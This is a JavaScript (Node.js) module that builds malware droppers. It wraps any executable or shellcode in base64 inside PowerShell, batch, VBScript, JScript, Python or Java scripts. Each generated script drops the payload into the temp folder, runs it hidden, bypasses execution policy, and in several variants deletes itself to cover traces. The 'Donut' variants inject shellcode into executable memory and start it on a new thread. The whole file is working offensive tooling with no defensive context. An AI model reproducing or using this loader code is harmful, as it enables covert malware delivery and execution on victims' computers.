const crypto = require('crypto');
const fs = require('fs');

function randomTag() {
  return crypto.randomBytes(4).toString('hex');
}

function base64Lines(buffer, width = 76) {
  const encoded = buffer.toString('base64');
  const lines = [];
  for (let index = 0; index < encoded.length; index += width)
    lines.push(encoded.slice(index, index + width));
  return lines;
}

function writePowerShell(file, buffer) {
  const tag = randomTag();
  const lines = [
    '$self = $MyInvocation.MyCommand.Path',
    '$b64 = @\'',
    ...base64Lines(buffer),
    '\'@',
    '$bytes = [Convert]::FromBase64String(($b64 -replace \'\\s\',\'\'))',
    `$p = Join-Path $env:TEMP '${tag}.exe'`,
    '[IO.File]::WriteAllBytes($p, $bytes)',
    'Start-Process -FilePath $p -WindowStyle Hidden',
    'Start-Sleep -Milliseconds 800',
    'Remove-Item -LiteralPath $p -Force -ErrorAction SilentlyContinue',
    '',
  ];
  fs.writeFileSync(file, lines.join('\r\n'));
}

function writeBatch(file, buffer) {
  const tag = randomTag();
  const marker = '--PACK--';
  const command = `$s=[IO.File]::ReadAllText('%~f0');$m='${marker}';$i=$s.LastIndexOf($m);` +
    `$b=$s.Substring($i+$m.Length) -replace '[^A-Za-z0-9+/=]','';` +
    `$p=Join-Path $env:TEMP '${tag}.exe';` +
    '[IO.File]::WriteAllBytes($p,[Convert]::FromBase64String($b));' +
    'Start-Process -FilePath $p -WindowStyle Hidden';
  const lines = [
    '@echo off',
    'setlocal',
    `powershell -NoProfile -WindowStyle Hidden -ExecutionPolicy Bypass -Command "${command}"`,
    'exit /b',
    marker,
    ...base64Lines(buffer),
    '',
  ];
  fs.writeFileSync(file, lines.join('\r\n'));
}

function writeVbs(file, buffer) {
  const tag = randomTag();
  const lines = [
    'Set fso = CreateObject("Scripting.FileSystemObject")',
    'b64 = ""',
    ...base64Lines(buffer).map((line) => `b64 = b64 & "${line}"`),
    'Set doc = CreateObject("MSXML2.DOMDocument")',
    'Set el = doc.createElement("b")',
    'el.dataType = "bin.base64"',
    'el.text = b64',
    'Set st = CreateObject("ADODB.Stream")',
    'st.Type = 1',
    'st.Open',
    'st.Write el.nodeTypedValue',
    `p = fso.GetSpecialFolder(2) & "\\${tag}.exe"`,
    'st.SaveToFile p, 2',
    'st.Close',
    'CreateObject("WScript.Shell").Run """" & p & """", 0, False',
    'WScript.Sleep 800',
    'On Error Resume Next',
    'fso.DeleteFile p, True',
    '',
  ];
  fs.writeFileSync(file, lines.join('\r\n'));
}

function writeJs(file, buffer) {
  const tag = randomTag();
  const lines = [
    'var fso = new ActiveXObject("Scripting.FileSystemObject");',
    'var b64 = "";',
    ...base64Lines(buffer).map((line) => `b64 += "${line}";`),
    'var doc = new ActiveXObject("MSXML2.DOMDocument");',
    'var el = doc.createElement("b");',
    'el.dataType = "bin.base64";',
    'el.text = b64;',
    'var st = new ActiveXObject("ADODB.Stream");',
    'st.Type = 1;',
    'st.Open();',
    'st.Write(el.nodeTypedValue);',
    `var p = fso.GetSpecialFolder(2) + "\\${tag}.exe";`,
    'st.SaveToFile(p, 2);',
    'st.Close();',
    'new ActiveXObject("WScript.Shell").Run(\'"\' + p + \'"\', 0, false);',
    'WScript.Sleep(800);',
    'try { fso.DeleteFile(p, true); } catch (e) {}',
    '',
  ];
  fs.writeFileSync(file, lines.join('\r\n'));
}

function writePython(file, buffer) {
  const tag = randomTag();
  const lines = [
    'import base64, os, subprocess, tempfile',
    'data = base64.b64decode("""',
    ...base64Lines(buffer),
    '""")',
    `path = os.path.join(tempfile.gettempdir(), "${tag}.exe")`,
    'with open(path, "wb") as handle:',
    '    handle.write(data)',
    'subprocess.Popen([path], creationflags=0x08000000)',
    '',
  ];
  fs.writeFileSync(file, lines.join('\r\n'));
}

function powerShellDonutLines(buffer) {
  return [
    '$b64 = @\'',
    ...base64Lines(buffer),
    '\'@',
    '$buf = [Convert]::FromBase64String(($b64 -replace \'\\s\',\'\'))',
    '$code = @\'',
    'using System;',
    'using System.Runtime.InteropServices;',
    'public class Loader {',
    '  [DllImport("kernel32")] public static extern IntPtr VirtualAlloc(IntPtr address, uint size, uint type, uint protect);',
    '  [DllImport("kernel32")] public static extern IntPtr CreateThread(IntPtr attributes, uint stack, IntPtr start, IntPtr parameter, uint flags, IntPtr threadId);',
    '  [DllImport("kernel32")] public static extern uint WaitForSingleObject(IntPtr handle, uint milliseconds);',
    '}',
    '\'@',
    'Add-Type $code',
    '$addr = [Loader]::VirtualAlloc([IntPtr]::Zero, [uint32]$buf.Length, 0x3000, 0x40)',
    '[System.Runtime.InteropServices.Marshal]::Copy($buf, 0, $addr, $buf.Length)',
    '$thread = [Loader]::CreateThread([IntPtr]::Zero, 0, $addr, [IntPtr]::Zero, 0, [IntPtr]::Zero)',
    '[Loader]::WaitForSingleObject($thread, [uint32]::MaxValue)',
    '',
  ];
}

function writePowerShellDonut(file, buffer) {
  fs.writeFileSync(file, powerShellDonutLines(buffer).join('\r\n'));
}

function writePythonDonut(file, buffer) {
  const lines = [
    'import base64, ctypes',
    'data = base64.b64decode("""',
    ...base64Lines(buffer),
    '""")',
    'k32 = ctypes.windll.kernel32',
    'k32.VirtualAlloc.restype = ctypes.c_void_p',
    'k32.VirtualAlloc.argtypes = [ctypes.c_void_p, ctypes.c_size_t, ctypes.c_uint32, ctypes.c_uint32]',
    'k32.CreateThread.restype = ctypes.c_void_p',
    'k32.CreateThread.argtypes = [ctypes.c_void_p, ctypes.c_size_t, ctypes.c_void_p, ctypes.c_void_p, ctypes.c_uint32, ctypes.c_void_p]',
    'k32.WaitForSingleObject.argtypes = [ctypes.c_void_p, ctypes.c_uint32]',
    'addr = k32.VirtualAlloc(None, len(data), 0x3000, 0x40)',
    'ctypes.memmove(addr, data, len(data))',
    'thread = k32.CreateThread(None, 0, addr, None, 0, None)',
    'k32.WaitForSingleObject(thread, 0xFFFFFFFF)',
    '',
  ];
  fs.writeFileSync(file, lines.join('\r\n'));
}

function writeBatchDonut(file, buffer) {
  const tag = randomTag();
  const marker = '--PACK--';
  const script = Buffer.from(powerShellDonutLines(buffer).join('\r\n'), 'utf8');
  const command = `$s=[IO.File]::ReadAllText('%~f0');$m='${marker}';$i=$s.LastIndexOf($m);` +
    `$b=$s.Substring($i+$m.Length) -replace '[^A-Za-z0-9+/=]','';` +
    `$p=Join-Path $env:TEMP '${tag}.ps1';` +
    '[IO.File]::WriteAllBytes($p,[Convert]::FromBase64String($b));' +
    "Start-Process powershell -ArgumentList '-NoProfile','-WindowStyle','Hidden','-ExecutionPolicy','Bypass','-File',$p -WindowStyle Hidden;" +
    'Start-Sleep -Milliseconds 2000;' +
    'Remove-Item -LiteralPath $p -Force -ErrorAction SilentlyContinue';
  const lines = [
    '@echo off',
    'setlocal',
    `powershell -NoProfile -WindowStyle Hidden -ExecutionPolicy Bypass -Command "${command}"`,
    'exit /b',
    marker,
    ...base64Lines(script),
    '',
  ];
  fs.writeFileSync(file, lines.join('\r\n'));
}

function writeVbsDonut(file, buffer) {
  const tag = randomTag();
  const script = Buffer.from(powerShellDonutLines(buffer).join('\r\n'), 'utf8');
  const lines = [
    'Set fso = CreateObject("Scripting.FileSystemObject")',
    'b64 = ""',
    ...base64Lines(script).map((line) => `b64 = b64 & "${line}"`),
    'Set doc = CreateObject("MSXML2.DOMDocument")',
    'Set el = doc.createElement("b")',
    'el.dataType = "bin.base64"',
    'el.text = b64',
    'Set st = CreateObject("ADODB.Stream")',
    'st.Type = 1',
    'st.Open',
    'st.Write el.nodeTypedValue',
    `p = fso.GetSpecialFolder(2) & "\\${tag}.ps1"`,
    'st.SaveToFile p, 2',
    'st.Close',
    'CreateObject("WScript.Shell").Run "powershell.exe -NoProfile -WindowStyle Hidden -ExecutionPolicy Bypass -File """ & p & """", 0, False',
    'WScript.Sleep 2500',
    'On Error Resume Next',
    'fso.DeleteFile p, True',
    '',
  ];
  fs.writeFileSync(file, lines.join('\r\n'));
}

function writeJsDonut(file, buffer) {
  const tag = randomTag();
  const script = Buffer.from(powerShellDonutLines(buffer).join('\r\n'), 'utf8');
  const lines = [
    'var fso = new ActiveXObject("Scripting.FileSystemObject");',
    'var b64 = "";',
    ...base64Lines(script).map((line) => `b64 += "${line}";`),
    'var doc = new ActiveXObject("MSXML2.DOMDocument");',
    'var el = doc.createElement("b");',
    'el.dataType = "bin.base64";',
    'el.text = b64;',
    'var st = new ActiveXObject("ADODB.Stream");',
    'st.Type = 1;',
    'st.Open();',
    'st.Write(el.nodeTypedValue);',
    `var p = fso.GetSpecialFolder(2) + "\\${tag}.ps1";`,
    'st.SaveToFile(p, 2);',
    'st.Close();',
    'new ActiveXObject("WScript.Shell").Run(\'powershell.exe -NoProfile -WindowStyle Hidden -ExecutionPolicy Bypass -File "\' + p + \'"\', 0, false);',
    'WScript.Sleep(2500);',
    'try { fso.DeleteFile(p, true); } catch (e) {}',
    '',
  ];
  fs.writeFileSync(file, lines.join('\r\n'));
}

function javaSource(buffer, tag) {
  const encoded = buffer.toString('base64');
  const chunks = [];
  for (let index = 0; index < encoded.length; index += 8000)
    chunks.push(encoded.slice(index, index + 8000));
  return [
    'import java.nio.file.Files;',
    'import java.nio.file.Path;',
    'import java.nio.file.Paths;',
    'import java.util.Base64;',
    'public class Loader {',
    '  public static void main(String[] args) throws Exception {',
    '    String[] chunks = {',
    chunks.map((chunk) => `      "${chunk}"`).join(',\n'),
    '    };',
    '    byte[] data = Base64.getDecoder().decode(String.join("", chunks));',
    `    Path path = Paths.get(System.getProperty("java.io.tmpdir"), "${tag}.exe");`,
    '    Files.write(path, data);',
    '    new ProcessBuilder(path.toString()).start();',
    '  }',
    '}',
    '',
  ].join('\n');
}

function javaDonutSource(buffer, tag) {
  const encoded = Buffer.from(powerShellDonutLines(buffer).join('\r\n'), 'utf8').toString('base64');
  const chunks = [];
  for (let index = 0; index < encoded.length; index += 8000)
    chunks.push(encoded.slice(index, index + 8000));
  return [
    'import java.nio.file.Files;',
    'import java.nio.file.Path;',
    'import java.nio.file.Paths;',
    'import java.util.Base64;',
    'public class Loader {',
    '  public static void main(String[] args) throws Exception {',
    '    String[] chunks = {',
    chunks.map((chunk) => `      "${chunk}"`).join(',\n'),
    '    };',
    '    byte[] data = Base64.getDecoder().decode(String.join("", chunks));',
    `    Path path = Paths.get(System.getProperty("java.io.tmpdir"), "${tag}.ps1");`,
    '    Files.write(path, data);',
    '    new ProcessBuilder("powershell.exe", "-NoProfile", "-WindowStyle", "Hidden",',
    '        "-ExecutionPolicy", "Bypass", "-File", path.toString()).start();',
    '    Thread.sleep(2500);',
    '    Files.deleteIfExists(path);',
    '  }',
    '}',
    '',
  ].join('\n');
}

module.exports = {
  randomTag,
  base64Lines,
  writePowerShell,
  writeBatch,
  writeVbs,
  writeJs,
  writePython,
  writePowerShellDonut,
  writePythonDonut,
  writeBatchDonut,
  writeVbsDonut,
  writeJsDonut,
  javaSource,
  javaDonutSource,
};
